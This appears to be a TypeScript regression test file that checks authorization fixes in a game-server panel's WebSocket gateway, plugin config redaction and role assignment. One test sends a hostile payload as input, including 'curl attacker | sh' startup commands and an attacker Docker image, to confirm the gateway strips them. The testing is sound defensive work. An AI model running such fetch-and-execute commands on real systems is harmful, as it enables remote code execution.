/**
 * Regression tests for the second-wave authorization fixes (2026-09 audit).
 *
 * Covers:
 * 1. server_control WS forwarding: client-supplied template/image/startup
 *    fields must NOT reach the agent (whitelist only).
 * 2. Gateway subscribe: bare node assignment (without node.update) must not
 *    grant console/server read of every server on the node.
 * 3. Plugin config redaction: password-typed runtime values are stripped for
 *    non-admin callers; the detail/frontend-manifest endpoints stay usable
 *    for non-admins (redaction, not 403).
 * 4. Roles: assignment requires authority over the role's scoped grants.
 */
import { describe, it, expect } from "vitest";
import { WebSocketGateway } from "../websocket/gateway.js";

const loggerStub: any = {
  child: () => loggerStub,
  info: () => {},
  warn: () => {},
  error: () => {},
  debug: () => {},
};

function makeClientSocket() {
  const sent: any[] = [];
  return {
    readyState: 1,
    sent,
    on: () => {},
    once: () => {},
    off: () => {},
    send: (data: any) => sent.push(data),
    close: () => {},
    terminate: () => {},
    ping: () => {},
  };
}

function makePrismaStub(): any {
  const stub: any = {
    systemSetting: { findUnique: async () => null, findFirst: async () => null },
    node: { findUnique: async () => null, update: async () => ({}) },
    server: {
      findUnique: async () => ({
        id: "s1",
        uuid: "u1",
        nodeId: "n1",
        ownerId: "owner",
        suspendedAt: null,
      }),
      findMany: async () => [],
    },
    serverAccess: { findUnique: async () => null },
    nodeAssignment: { findFirst: async () => null, findMany: async () => [] },
    role: { findMany: async () => [] },
    roleGrant: { findMany: async () => [] },
    roleServerGrant: { findMany: async () => [] },
    roleNodeGrant: { findMany: async () => [] },
    apikey: { findUnique: async () => null },
  };
  stub.user = {
    findUnique: async ({ where }: any) => ({
      id: where?.id,
      banned: false,
      lockedUntil: null,
      roles: (await stub.role.findMany({ where: { users: { some: { id: where?.id } } } })).map(
        (role: any, index: number) => ({
          id: role.id ?? `role-${index}`,
          name: role.name ?? `Role ${index}`,
          permissions: role.permissions ?? [],
          personalForUserId: null,
          migratedFrom: [],
          administratorLevel: false,
        }),
      ),
      personalRole: null,
    }),
  };
  stub.serverAccess.findMany = async ({ where }: any) => {
    const userId = where?.userId ?? "subuser";
    const serverId = where?.serverId ?? "s1";
    const access = await stub.serverAccess.findUnique({
      where: { userId_serverId: { userId, serverId } },
    });
    if (!access) return [];
    const server = await stub.server.findUnique({ where: { id: serverId } });
    return [{
      id: `access-${userId}-${serverId}`,
      userId,
      serverId,
      permissions: access.permissions ?? [],
      grantedById: null,
      systemOwnerGrant: false,
      server: { ownerId: server?.ownerId ?? "owner" },
    }];
  };
  stub.nodeAssignment.findMany = async ({ where }: any) => {
    const userId = where?.OR?.[0]?.userId;
    const assignment = await stub.nodeAssignment.findFirst({ where: { userId } });
    return assignment ? [{
      ...assignment,
      userId: assignment.userId ?? userId,
      roleId: assignment.roleId ?? null,
      expiresAt: assignment.expiresAt ?? null,
    }] : [];
  };
  return stub;
}

describe("WS server_control payload whitelist", () => {
  it("strips client-supplied image/startup fields before forwarding to the agent", async () => {
    const prisma: any = makePrismaStub();
    // Restart requires both start and stop (mirrors HTTP POST /:id/restart).
    prisma.serverAccess.findUnique = async () => ({
      permissions: ["server.start", "server.stop"],
    });
    const gw: any = new WebSocketGateway(prisma, loggerStub);
    const agentReceived: any[] = [];
    const agentSocket = makeClientSocket();
    (agentSocket as any).send = (d: any) => agentReceived.push(d);
    gw.agents.set("n1", {
      nodeId: "n1",
      socket: agentSocket,
      authenticated: true,
      lastHeartbeat: Date.now(),
    });
    const client = {
      userId: "subuser",
      socket: makeClientSocket(),
      authenticated: true,
      subscriptions: new Set<string>(),
    };
    gw.clients.set("c1", client);

    await gw.handleClientMessage(
      "c1",
      JSON.stringify({
        type: "server_control",
        serverId: "s1",
        action: "restart",
        startupCommand: "curl attacker | sh",
        dockerImage: "attacker/image:latest",
        image: "attacker/image:latest",
        template: {
          startup: "curl attacker | sh",
          image: "attacker/image:latest",
          stopCommand: "/bin/sh -c 'graceful stop'",
        },
        environment: { EVIL: "yes" },
      }),
    );

    expect(agentReceived.length).toBe(1);
    const forwarded = JSON.parse(agentReceived[0]);
    expect(forwarded.type).toBe("server_control");
    expect(forwarded.action).toBe("restart");
    expect(forwarded.serverUuid).toBe("u1");
    // Dangerous client-controlled fields must not survive forwarding:
    expect(forwarded.startupCommand).toBeUndefined();
    expect(forwarded.dockerImage).toBeUndefined();
    expect(forwarded.image).toBeUndefined();
    expect(forwarded.environment).toBeUndefined();
    expect(forwarded.template?.startup).toBeUndefined();
    expect(forwarded.template?.image).toBeUndefined();
    // stopCommand is NOT preserved: the agent writes it to the game process
    // stdin, so a server.stop holder could run arbitrary console commands
    // without console.write. Stop policy comes from the stored template on
    // panel-initiated power routes, not from this socket frame.
    expect(forwarded.template?.stopCommand).toBeUndefined();
    expect(forwarded.template?.sendSignalTo).toBeUndefined();
    gw.destroy();
  });

  it("whitelists exactly the intended keys for a plain power action", async () => {
    const prisma: any = makePrismaStub();
    prisma.serverAccess.findUnique = async () => ({
      permissions: ["server.stop"],
    });
    const gw: any = new WebSocketGateway(prisma, loggerStub);
    const agentReceived: any[] = [];
    const agentSocket = makeClientSocket();
    (agentSocket as any).send = (d: any) => agentReceived.push(d);
    gw.agents.set("n1", {
      nodeId: "n1",
      socket: agentSocket,
      authenticated: true,
      lastHeartbeat: Date.now(),
    });
    const client = {
      userId: "subuser",
      socket: makeClientSocket(),
      authenticated: true,
      subscriptions: new Set<string>(),
    };
    gw.clients.set("c2", client);

    await gw.handleClientMessage(
      "c2",
      JSON.stringify({
        type: "server_control",
        serverId: "s1",
        action: "stop",
        injectedArbitrary: { nested: "payload" },
      }),
    );

    const forwarded = JSON.parse(agentReceived[0]);
    expect(Object.keys(forwarded).sort()).toEqual(
      ["action", "serverId", "serverUuid", "suspended", "type"],
    );
    gw.destroy();
  });
});

describe("WS subscribe authorization (bare node grant)", () => {
  it("denies subscribe for a bare node assignment without node.update", async () => {
    const prisma: any = makePrismaStub();
    prisma.nodeAssignment.findFirst = async () => ({
      id: "na-bare-node",
      nodeId: "n1",
      userId: "nodeuser",
      expiresAt: null,
    });
    const gw: any = new WebSocketGateway(prisma, loggerStub);
    const client = {
      userId: "nodeuser",
      socket: makeClientSocket(),
      authenticated: true,
      subscriptions: new Set<string>(),
    };
    gw.clients.set("c3", client);

    await gw.handleClientMessage(
      "c3",
      JSON.stringify({ type: "subscribe", serverId: "s1" }),
    );

    const errors = client.socket.sent
      .map((d: any) => JSON.parse(d))
      .filter((m: any) => m.type === "error");
    expect(errors.some((e: any) => e.error === "PERMISSION_DENIED")).toBe(true);
    expect(client.subscriptions.has("s1")).toBe(false);
    gw.destroy();
  });

  it("allows subscribe when node assignment is paired with node.update", async () => {
    const prisma: any = makePrismaStub();
    const gw: any = new WebSocketGateway(prisma, loggerStub);
    // Pair the legacy node.manage permission with an assignment through the
    // same resolver path used in production.
    prisma.role.findMany = async () => [{ permissions: ["node.update", "server.read"] }];
    prisma.nodeAssignment.findFirst = async () => ({
      id: "na-node-manager",
      nodeId: "n1",
      userId: "nodemanager",
      expiresAt: null,
    });
    (gw as any).requestConsoleStream = async () => {};
    (gw as any).sendToAgent = async () => true;
    const client = {
      userId: "nodemanager",
      socket: makeClientSocket(),
      authenticated: true,
      subscriptions: new Set<string>(),
    };
    gw.clients.set("c4", client);

    await gw.handleClientMessage(
      "c4",
      JSON.stringify({ type: "subscribe", serverId: "s1" }),
    );

    expect(client.subscriptions.has("s1")).toBe(true);
    gw.destroy();
  });
});

describe("plugin config redaction (static contract)", () => {
  it("detail/frontend-manifest redact instead of blocking non-admins", async () => {
    const fs = await import("fs");
    const src = await fs.promises.readFile(
      new URL("../routes/plugins.ts", import.meta.url),
      "utf8",
    );
    expect(src).toContain("redactPluginConfigForNonAdmin");
    expect(src).toContain("type === 'password'");
    expect(src).toContain("return {};");
    // ensureAdmin must NOT be used in the config ternaries (it 403s regular
    // users and breaks plugin UIs); the pure predicate is used instead.
    expect(src).toContain("isAdminCaller");
    expect(src).not.toMatch(/config:\s*ensureAdmin/);
  });

  it("only settings.write (or *) reveals the stored config (GHSA-35wg-f6pg-pwwh)", async () => {
    const fs = await import("fs");
    const src = await fs.promises.readFile(
      new URL("../routes/plugins.ts", import.meta.url),
      "utf8",
    );
    // Both projections — plugin detail and frontend manifest — must gate the
    // plaintext config on the write tier; settings.read is read-only delegated.
    expect(src).not.toMatch(
      /isAdminCaller\(request, 'settings\.read'\)\s*\?\s*plugin\.manifest\.config/,
    );
    const writeGates = (
      src.match(/isAdminCaller\(request, 'settings\.write'\)/g) ?? []
    ).length;
    expect(writeGates).toBeGreaterThanOrEqual(2); // plugin detail + frontend manifest
    // The save route itself stays settings.write.
    expect(src).toContain("ensureAdmin(request, reply, 'settings.write')");
    // Masked secrets are write-only on the save path.
    expect(src).toContain("PLUGIN_SECRET_MASK");
    expect(src).toContain("isPasswordConfigKey");
  });
});

describe("role assignment scoped-grant authority (static contract)", () => {
  it("assignment validates RoleServerGrant/RoleNodeGrant permissions", async () => {
    const fs = await import("fs");
    const src = await fs.promises.readFile(
      new URL("../routes/roles.ts", import.meta.url),
      "utf8",
    );
    const shared = await fs.promises.readFile(
      new URL("../routes/roles-shared.ts", import.meta.url),
      "utf8",
    );
    expect(src).toContain("roleServerGrant.findMany");
    expect(src).toContain("roleNodeGrant.findMany");
    expect(src).toContain("assertGrantChangesCovered");
    expect(shared).toContain("Cannot grant permissions you don't have");
  });
});

describe("node agent-key minting requires node-manage path (static contract)", () => {
  it("deployment-token and api-key routes check target-aware node.agent_control", async () => {
    const fs = await import("fs");
    const src = await fs.promises.readFile(
      new URL("../routes/nodes/core.ts", import.meta.url),
      "utf8",
    );
    const gates = src.match(/canNode\(principal, "node\.agent_control", nodeId\)/g) ?? [];
    expect(gates.length).toBeGreaterThanOrEqual(2);
  });
});
